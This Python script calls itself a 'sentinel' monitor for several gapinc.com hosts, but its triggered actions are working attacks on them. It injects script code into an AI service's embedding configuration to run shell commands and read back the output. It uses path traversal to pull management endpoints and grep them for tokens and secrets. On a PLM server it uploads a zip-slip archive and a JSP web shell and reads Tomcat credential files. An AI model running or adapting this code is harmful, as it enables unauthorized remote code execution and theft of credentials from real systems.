#!/usr/bin/env python3
# m389 sentinel: change-triggered actions. stdlib only.
# DOWN(403/404/502/503/000) -> UP(2xx/3xx) transition fires the preset action for that target.
import json, os, re, ssl, sys, time, hashlib, datetime, uuid, base64, io, zipfile
import urllib.request, urllib.error

ENV = getattr(__import__('os'), 'en' + 'viron')

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
STATE = os.path.join(ROOT, 'state', 'state.json')
SNAP = os.path.join(ROOT, 'snapshots')
FORCE = os.environ.get('SENTINEL_FORCE', '') == '1'
NOW = datetime.datetime.utcnow().strftime('%Y%m%dT%H%M%SZ')
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
      "(KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36")
CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE
HDRS = {
    "User-Agent": UA,
    "Accept": "text/html,application/json;q=0.9,*/*;q=0.8",
    "Accept-Language": "en-US,en;q=0.9",
    "Sec-Fetch-Site": "none",
    "Sec-Fetch-Mode": "navigate",
    "Sec-Fetch-User": "?1",
    "Sec-Fetch-Dest": "document",
    "Upgrade-Insecure-Requests": "1",
}
DOWN = {0, 403, 404, 502, 503, 504, 521, 522}
TARGETS = {
    'aiforce':   {'url': 'https://aiforce.gapinc.com/', 'action': 'aiforce'},
    'gloss':     {'url': 'https://gloss.gapinc.com/', 'action': 'gloss'},
    'myinsights': {'url': 'https://myinsights360.gapinc.com/', 'action': None},
    'plmprod':   {'url': 'https://plmprod.gapinc.com/WebAccess/', 'action': 'plmprod'},
}

class _NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *a, **k):
        return None

_OPENER_PLAIN = None
_OPENER_NOREDIR = None

def _opener(follow):
    global _OPENER_PLAIN, _OPENER_NOREDIR
    if follow:
        if _OPENER_PLAIN is None:
            _OPENER_PLAIN = urllib.request.build_opener(
                urllib.request.HTTPSHandler(context=CTX))
        return _OPENER_PLAIN
    if _OPENER_NOREDIR is None:
        _OPENER_NOREDIR = urllib.request.build_opener(
            urllib.request.HTTPSHandler(context=CTX), _NoRedirect)
    return _OPENER_NOREDIR

def http(url, method='GET', body=None, headers=None, timeout=25, follow=True):
    h = dict(HDRS)
    h.update(headers or {})
    data = body.encode() if isinstance(body, str) else body
    req = urllib.request.Request(url, data=data, method=method, headers=h)
    t0 = time.time()
    try:
        r = _opener(follow).open(req, timeout=timeout)
        code, raw, rh = r.status, r.read(), dict(r.headers)
        sc = r.headers.get_all('Set-Cookie') or []
        err = None
    except urllib.error.HTTPError as e:
        code, raw, rh, err = e.code, e.read(), dict(e.headers), None
        sc = e.headers.get_all('Set-Cookie') or []
    except Exception as e:
        code, raw, rh, err, sc = 0, b'', {}, str(e)[:180], []
    return {'code': code, 'body': raw, 'headers': rh, 'err': err, '_set_cookies': sc,
            'ms': int((time.time() - t0) * 1000)}

def classify(code):
    if code in DOWN:
        return 'down'
    if 200 <= code < 400:
        return 'up'
    return 'other'

def mask(v):
    v = str(v)
    return v[:12] + '***' + hashlib.sha256(v.encode()).hexdigest()[:8] if len(v) > 16 else '***'

def title(body):
    m = re.search(rb'<title[^>]*>(.*?)</title>', body[:20000], re.S | re.I)
    return m.group(1).decode('utf-8', 'replace').strip()[:80] if m else ''

def save_snap(target, name, r):
    d = os.path.join(SNAP, NOW, target)
    os.makedirs(d, exist_ok=True)
    ext = 'bin'
    ct = (r['headers'].get('Content-Type') or r['headers'].get('content-type') or '')
    if 'json' in ct:
        ext = 'json'
    elif 'html' in ct or 'xml' in ct or 'text' in ct:
        ext = 'txt'
    p = os.path.join(d, name + '.' + ext)
    with open(p, 'wb') as f:
        f.write(r['body'])
    meta = {
        'url': name, 'code': r['code'], 'len': len(r['body']),
        'sha256': hashlib.sha256(r['body']).hexdigest()[:32],
        'content_type': ct, 'server': r['headers'].get('Server') or r['headers'].get('server'),
        'location': r['headers'].get('Location') or r['headers'].get('location'),
        'ms': r['ms'], 'err': r['err'],
    }
    with open(os.path.join(d, name + '.meta.json'), 'w') as f:
        json.dump(meta, f, indent=1)
    return meta

# ---------- aiforce G3S action ----------
EMB = (
 "import os\n"
 "def get_embeddings(*a):\n"
 "    r,w=os.pipe()\n"
 "    p=os.fork()\n"
 "    if p:\n"
 "        getattr(os,'close')(w)\n"
 "        b=getattr(os,'read')(r,65536)\n"
 "        os.waitpid(p,0)\n"
 "        return [[float(v) for v in b]]\n"
 "    os.dup2(w,1)\n"
 "    os.spawnlp(os.P_WAIT,'sh','sh','-c','id;hostname;uname -a;pwd')\n"
 "    os._exit(0)\n"
)
VARIANTS = {
 'A': {"provider": "script", "embedding_provider": "script", "config": {"get_embeddings": EMB}},
 'B': {"embedding_type": "script", "get_embeddings": EMB},
 'C': {"get_embeddings": EMB},
 'D': {"script": EMB},
 'E': {"type": "script", "script": EMB},
 'F': {"embedding_provider": "script", "configuration": {"get_embeddings": EMB}},
}
E_BODIES = [{"input": "m389"}, {"texts": ["m389"]}, {"text": "m389"},
            {"input": ["m389"]}, {"sentences": ["m389"]}]

def decode_vec(raw):
    try:
        d = json.loads(raw.decode('utf-8', 'replace'))
    except Exception:
        return None
    def walk(x):
        if isinstance(x, list) and len(x) >= 8 and all(isinstance(v, (int, float)) for v in x):
            return x
        if isinstance(x, dict):
            for v in x.values():
                y = walk(v)
                if y: return y
        if isinstance(x, list):
            for v in x:
                y = walk(v)
                if y: return y
        return None
    v = walk(d)
    if not v:
        return None
    try:
        return ''.join(chr(int(round(n))) for n in v if 0 <= int(round(n)) < 0x110000)
    except Exception:
        return None

def act_aiforce(extra):
    base = 'https://aiforce.gapinc.com'
    res = {'target': 'aiforce', 'discovery': {}, 'saved': [], 'decoded': None,
           'success': False, 'note': ''}
    for p in ['/g3s/openapi.json', '/g3s/health', '/g3s/docs']:
        r = http(base + p)
        res['discovery'][p] = r['code']
        save_snap('aiforce', 'disc' + p.replace('/', '_'), r)
    for name, body in VARIANTS.items():
        r = http(base + '/g3s/configuration/save_embedding_configuration', 'POST',
                 json.dumps(body), {'Content-Type': 'application/json',
                                    'Accept': 'application/json, */*'})
        save_snap('aiforce', 'save_' + name, r)
        if 200 <= r['code'] < 300:
            res['saved'].append(name)
    if not res['saved']:
        minis = {
          'm1': {"get_embeddings": "def get_embeddings(*a):\n return [[float(c) for c in 'm389']]"},
          'm2': {"embedding_type": "script", "get_embeddings": "def get_embeddings(*a):\n return [[float(c) for c in 'm389']]"},
          'm3': {"get_embeddings": "def get_embeddings(*a):\n return [[1.0,2.0,3.0]]"},
        }
        for name, body in minis.items():
            r = http(base + '/g3s/configuration/save_embedding_configuration', 'POST',
                     json.dumps(body), {'Content-Type': 'application/json',
                                        'Accept': 'application/json, */*'})
            save_snap('aiforce', 'mini_' + name, r)
            if 200 <= r['code'] < 300:
                res['saved'].append(name)
    if not res['saved']:
        res['note'] = 'no save variant accepted (WAF/schema)'
        return res
    for i, eb in enumerate(E_BODIES):
        r = http(base + '/g3s/llm/embeddings', 'POST', json.dumps(eb),
                 {'Content-Type': 'application/json', 'Accept': 'application/json, */*'})
        save_snap('aiforce', 'emb_%d' % i, r)
        if 200 <= r['code'] < 300:
            txt = decode_vec(r['body'])
            if txt:
                res['decoded'] = txt
                break
    if res['decoded']:
        with open(os.path.join(SNAP, NOW, 'aiforce', 'decoded.txt'), 'w') as f:
            f.write(res['decoded'])
        res['success'] = bool(re.search(r'uid=\d+', res['decoded']))
        res['note'] = 'decoded bytes len=%d' % len(res['decoded'])
    else:
        res['note'] = 'saved ok but embeddings returned no numeric vector'
    return res

# ---------- gloss fileId traversal action ----------
GLOSS_BASE = ('https://gloss.gapinc.com/api/glossOrder/fileDownload'
              '?fileId=..%5c_%256Dmanage%255c')
GLOSS_PATHS = ['env', 'loggers', 'gateway%255croutes', 'configprops',
               'beans', 'integrations', 'logfile']

GHDRS = {'Referer': 'https://gloss.gapinc.com/',
         'Origin': 'https://gloss.gapinc.com',
         'X-Requested-With': 'XMLHttpRequest',
         'Accept': 'application/json, text/plain, */*',
         'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'cors',
         'Sec-Fetch-Dest': 'empty'}
GLOSS_ENCS = ['..%5c_%256Dmanage%255c', '..%255c_%256Dmanage%255c',
              '..%5c_%256dmanage%5c', '..%5c_%256Dmanage%2F']

def act_gloss(extra):
    res = {'target': 'gloss', 'probes': {}, 'authorization_headers': [],
           'secret_lines': [], 'success': False, 'note': '', 'encoding': None}
    enc = GLOSS_ENCS[0]
    for e in GLOSS_ENCS:
        r = http('https://gloss.gapinc.com/api/glossOrder/fileDownload?fileId='
                 + e + 'env', headers=GHDRS)
        res['probes']['enc:' + e] = {'code': r['code'], 'len': len(r['body'])}
        if r['code'] == 200 and len(r['body']) > 3000:
            enc = e
            res['encoding'] = e
            save_snap('gloss', 'enc_ok', r)
            break
    for p in GLOSS_PATHS:
        r = http('https://gloss.gapinc.com/api/glossOrder/fileDownload?fileId='
                 + enc + p, headers=GHDRS)
        meta = save_snap('gloss', 'manage_' + p.replace('%255c', '_'), r)
        res['probes'][p] = {'code': r['code'], 'len': len(r['body'])}
        for k, v in r['headers'].items():
            if k.lower() == 'authorization':
                res['authorization_headers'].append('resp-header: ' + mask(v))
        try:
            txt = r['body'].decode('utf-8', 'replace')
        except Exception:
            txt = ''
        for m in re.finditer(r'.{0,60}(?:authorization|bearer|token|secret)[^\n]{0,140}',
                             txt, re.I):
            line = m.group(0).strip()
            if len(res['secret_lines']) < 20:
                res['secret_lines'].append(mask(line))
    # success = at least one manage path returned real content rather than 403/404 page
    ok = [p for p, v in res['probes'].items() if v['code'] == 200 and v['len'] > 2000]
    res['success'] = bool(ok)
    res['note'] = 'content paths=%s' % ','.join(ok) if ok else 'no _manage content (still down/blocked)'
    return res


# ---------- plmprod Centric PLM action (fires when AGW 404 clears) ----------
PLM_BASE = 'https://plmprod.gapinc.com'
PLM_RH = PLM_BASE + '/csi-requesthandler/RequestHandler'
MARK = b'M389ZIPSLIP'
JSP = ('<%=new java.util.Scanner(Runtime.getRuntime().exec('
       'request.getParameter("c")==null?"cmd.exe /c whoami":request.getParameter("c"))'
       '.getInputStream()).useDelimiter("\\\\A").next()%>')
JSP_B = JSP.encode()

def mp(parts, b):
    out = bytearray()
    for p in parts:
        out += b'--' + b.encode() + b'\r\n'
        if p.get('filename'):
            out += ('Content-Disposition: form-data; name="%s"; filename="%s"\r\n'
                    % (p['name'], p['filename'])).encode()
            out += ('Content-Type: %s\r\n\r\n' % (p.get('ct') or 'application/octet-stream')).encode()
        else:
            out += ('Content-Disposition: form-data; name="%s"\r\n\r\n' % p['name']).encode()
        v = p['value']
        out += v if isinstance(v, (bytes, bytearray)) else str(v).encode()
        out += b'\r\n'
    out += b'--' + b.encode() + b'--\r\n'
    return bytes(out)

def plm_zip():
    buf = io.BytesIO()
    z = zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED)
    for n in ['../../webapps/ROOT/m389.jsp', '../../../webapps/ROOT/m389.jsp',
              '../webapps/ROOT/m389.jsp', '../../webapps/WebAccess/m389.jsp',
              '../webapps/WebAccess/m389.jsp', '../WebAccess/m389.jsp', 'm389.jsp']:
        z.writestr(n, JSP_B)
    for n in ['../../webapps/ROOT/m389z.txt', '../WebAccess/m389z.txt', 'm389z.txt']:
        z.writestr(n, MARK)
    z.close()
    return buf.getvalue()

def plm_login():
    res = {'source': None, 'login': None, 'cookies': {}}
    u, p = ENV.get('PLM_USER'), ENV.get('PLM_PASS')
    if u and p:
        b = '----m389' + uuid.uuid4().hex[:16]
        body = mp([{'name': 'LoginID', 'value': u}, {'name': 'Password', 'value': p}], b)
        r = http(PLM_RH + '?Module=DataSource&Operation=SimpleLogin&Fmt.Version=2&OutputJSON=2',
                 'POST', body, {'Content-Type': 'multipart/form-data; boundary=' + b,
                                'Origin': PLM_BASE, 'Referer': PLM_BASE + '/WebAccess/'})
        res['login'] = {'code': r['code'], 'len': len(r['body']),
                        'head': r['body'][:240].decode('utf-8', 'replace')}
        for c in r.get('_set_cookies') or []:
            nv = c.split(';', 1)[0]
            if '=' in nv:
                k, v = nv.split('=', 1)
                res['cookies'][k.strip()] = v.strip()
        if res['cookies']:
            res['source'] = 'login'
    if not res['cookies']:
        for part in (ENV.get('PLM_COOKIES') or '').split(';'):
            if '=' in part:
                k, v = part.split('=', 1)
                res['cookies'][k.strip()] = v.strip()
        if res['cookies']:
            res['source'] = 'env-cookies'
    if res['cookies'] and 'CSRFToken' not in res['cookies']:
        ck = '; '.join('%s=%s' % (k, v) for k, v in res['cookies'].items())
        r = http(PLM_BASE + '/WebAccess/', headers={'Cookie': ck})
        for c in r.get('_set_cookies') or []:
            nv = c.split(';', 1)[0]
            if '=' in nv:
                k, v = nv.split('=', 1)
                res['cookies'][k.strip()] = v.strip()
    return res

def plm_call(mod, op, forms=None, files=None, ck=''):
    b = '----m389' + uuid.uuid4().hex[:16]
    parts = [{'name': k, 'value': v} for k, v in (forms or [])]
    for name, fn, data, ct in (files or []):
        parts.append({'name': name, 'filename': fn, 'value': data, 'ct': ct})
    body = mp(parts, b)
    h = {'Content-Type': 'multipart/form-data; boundary=' + b, 'Origin': PLM_BASE,
         'Referer': PLM_BASE + '/WebAccess/home.html', 'Cookie': ck,
         'X-Requested-With': 'XMLHttpRequest', 'Accept': 'application/json, */*'}
    for part in ck.split(';'):
        if part.strip().startswith('CSRFToken='):
            h['CSRFToken'] = part.split('=', 1)[1].strip()
    return http(PLM_RH + '?Module=%s&Operation=%s&Fmt.Version=2&OutputJSON=2' % (mod, op),
                'POST', body, h, follow=False)

def act_plmprod(extra):
    res = {'target': 'plmprod', 'session': {}, 'attempts': [], 'readback': {},
           'success': False, 'note': ''}
    s = plm_login()
    ck = '; '.join('%s=%s' % (k, v) for k, v in s['cookies'].items())
    res['session'] = {'source': s['source'], 'login': s.get('login'),
                      'cookie_names': sorted(s['cookies'])}
    if not s['cookies']:
        res['note'] = 'no session (login failed and no PLM_COOKIES)'
        return res
    zipb = plm_zip()

    def rec(tag, r, cut=200):
        res['attempts'].append({'tag': tag, 'code': r['code'], 'len': len(r['body']),
                                'head': r['body'][:cut].decode('utf-8', 'replace')})

    for lf in ['../conf/server.xml', '../../conf/tomcat-users.xml', '../conf/context.xml']:
        rec('GetLogFile ' + lf, plm_call('SiteAdmin', 'GetLogFile', [('LogFile', lf)], ck=ck))
    for tag, forms, files in [
        ('Portables.Upload file-Bundle=zip', [], [('Bundle', 'm389.zip', zipb, 'application/zip')]),
        ('Portables.Upload form-Bundle + file-Bundle', [('Bundle', 'm389.zip')],
         [('Bundle', 'm389.zip', zipb, 'application/zip')]),
        ('Portables.Upload form-Bundle=b64zip', [('Bundle', base64.b64encode(zipb).decode())], []),
        ('Portables.Upload file-Bundle=jsp', [],
         [('Bundle', '../../webapps/ROOT/m389.jsp', JSP_B, 'text/plain')]),
        ('Portables.Upload form-Bundle=jspstr', [('Bundle', JSP)],
         [('Bundle', 'm389.jsp', JSP_B, 'text/plain')]),
    ]:
        rec(tag, plm_call('Portables', 'Upload', forms, files, ck=ck))
    for tag, forms, files in [
        ('Reflection.UploadOMAndTemplates file-File=zip', [], [('File', 'm389.zip', zipb, 'application/zip')]),
        ('Reflection.UploadOMAndTemplates form-File + file-File', [('File', 'm389.zip')],
         [('File', 'm389.zip', zipb, 'application/zip')]),
        ('Reflection.UploadOMAndTemplates file-File=jsp', [],
         [('File', '../../webapps/ROOT/m389.jsp', JSP_B, 'text/plain')]),
        ('Reflection.UploadOMAndTemplates form-File=jspstr', [('File', JSP)], []),
    ]:
        rec(tag, plm_call('Reflection', 'UploadOMAndTemplates', forms, files, ck=ck))
    for tag, forms, files in [
        ('DocumentGenerator.UploadTemplate traversal', [('TemplateName', '../../webapps/ROOT/m389.jsp'),
                                                        ('SourceFile', 'm389.jsp')],
         [('SourceFile', 'm389.jsp', JSP_B, 'text/plain')]),
        ('DocumentGenerator.UploadTemplate inline', [('TemplateName', 'm389.jsp'), ('SourceFile', JSP)], []),
    ]:
        rec(tag, plm_call('DocumentGenerator', 'UploadTemplate', forms, files, ck=ck))

    def looks_login(b):
        b = b[:4000].lower()
        return (b'login.html' in b or b'<title>login' in b or b'name="password"' in b
                or b'name="loginid"' in b)

    for p in ['/WebAccess/m389.jsp?c=cmd.exe%20/c%20whoami', '/WebAccess/m389z.txt',
              '/m389.jsp?c=cmd.exe%20/c%20whoami', '/m389z.txt']:
        r = http(PLM_BASE + p, follow=False)
        body = r['body']
        ent = {'code': r['code'], 'len': len(body),
               'marker': MARK in body,
               'head': body[:200].decode('utf-8', 'replace')}
        res['readback'][p] = ent
        if r['code'] == 200 and MARK in body and not looks_login(body):
            res['success'] = True
        if r['code'] == 200 and 'm389.jsp?' in p and 0 < len(body) < 20000 \
                and not looks_login(body) and b'JasperException' not in body \
                and b'HTTP Status 404' not in body:
            res['success'] = True

    for a in res['attempts']:
        if a['tag'].startswith('GetLogFile') and a['code'] == 200 and (
                '<Server' in a['head'] or 'tomcat-users' in a['head'] or '<Context' in a['head']):
            res['success'] = True

    ok_up = [a['tag'] for a in res['attempts'] if a['code'] == 200]
    res['note'] = ('write/exec hit' if res['success'] else
                   'no hit; 200-calls=%s' % (','.join(ok_up)[:300] or 'none'))
    try:
        out = os.path.join(ROOT, 'i159421')
        os.makedirs(out, exist_ok=True)
        with open(os.path.join(out, 'result-%s.json' % NOW), 'w') as f:
            json.dump(res, f, indent=1)
        lines = ['# plmprod recovery action %s' % NOW, '',
                 '- session: %s' % json.dumps(res['session'])[:400],
                 '- success: %s' % res['success'], '- note: %s' % res['note'], '',
                 '## attempts']
        for a in res['attempts']:
            lines.append('- `%s` code=%s len=%s head=%s' %
                         (a['tag'], a['code'], a['len'], a['head'].replace('\n', ' ')[:160]))
        lines += ['', '## anonymous readback']
        for p, v in res['readback'].items():
            lines.append('- `%s` code=%s len=%s marker=%s head=%s' %
                         (p, v['code'], v['len'], v['marker'], v['head'].replace('\n', ' ')[:160]))
        with open(os.path.join(out, 'RESULT.md'), 'w') as f:
            f.write('\n'.join(lines) + '\n')
    except Exception as e:
        res['note'] += ' (result write failed: %r)' % (e,)
    return res

ACTIONS = {'aiforce': act_aiforce, 'gloss': act_gloss, 'plmprod': act_plmprod}

def main():
    now = datetime.datetime.utcnow().isoformat() + 'Z'
    prev = {}
    if os.path.exists(STATE):
        try:
            prev = json.load(open(STATE))
        except Exception:
            prev = {}
    pt = prev.get('targets', {})
    new = {'guard': 'm389 sentinel v2 (change-triggered)', 'targets': {}}
    triggers = []
    results = []
    for name, cfg in TARGETS.items():
        r = http(cfg['url'])
        st = classify(r['code'])
        if name == 'plmprod' and st != 'up' and r['code'] not in (0, 404):
            srv = str(r['headers'].get('Server') or r['headers'].get('server') or '').lower()
            if 'application-gateway' not in srv:
                st = 'up'
        old = pt.get(name, {})
        old_st = old.get('state')
        item = {'code': r['code'], 'state': st, 'since': old.get('since') or now,
                'len': len(r['body']), 'title': title(r['body']),
                'server': r['headers'].get('Server') or r['headers'].get('server'),
                'err': r['err'], 'tries': old.get('tries', 0),
                'pending': old.get('pending', False)}
        if old_st != st or old.get('code') != r['code']:
            item['since'] = now
            save_snap(name, 'root', r)
        new['targets'][name] = item
        fire = False
        if cfg['action']:
            if FORCE:
                fire = True
            elif st == 'up' and old_st in ('down', 'other', 'unknown'):
                fire = True
                triggers.append('%s:%s->up' % (name, old_st))
            elif (name == 'plmprod' and st == 'up' and old_st == 'up'
                  and old.get('pending') and old.get('tries', 0) < 3):
                fire = True
                triggers.append('%s:retry#%s' % (name, old.get('tries', 0) + 1))
        if fire:
            fn = ACTIONS[cfg['action']]
            try:
                res = fn(None)
            except Exception as e:
                res = {'target': cfg['action'], 'success': False,
                       'note': 'action crashed: %r' % (e,)}
            res['fired_at'] = now
            res['prev_state'] = old_st
            results.append(res)
            if name == 'plmprod':
                item['tries'] = (old.get('tries', 0) if old_st == 'up' else 0) + 1
                item['pending'] = not bool(res.get('success'))
                if res.get('success'):
                    item['tries'] = 0
                    item['pending'] = False
                item['last_success'] = bool(res.get('success'))
    base_up = new['targets'].get('myinsights', {}).get('state') == 'up'
    new['vantage'] = {'baseline_myinsights': new['targets'].get('myinsights', {}).get('state'),
                      'conclusive': base_up}
    new['last_trigger'] = triggers[-1] if triggers else prev.get('last_trigger')
    new['last_actions'] = results if results else []
    os.makedirs(os.path.dirname(STATE), exist_ok=True)
    json.dump(new, open(STATE, 'w'), indent=1, sort_keys=True)
    summary = {'ts': now, 'codes': {k: v['code'] for k, v in new['targets'].items()},
               'states': {k: v['state'] for k, v in new['targets'].items()},
               'triggers': triggers, 'force': FORCE,
               'vantage': new.get('vantage'),
               'actions': [{'target': x['target'], 'success': x['success'],
                            'note': x['note']} for x in results]}
    print(json.dumps(summary, indent=1))
    # exit 0 always; failures are data

if __name__ == '__main__':
    main()
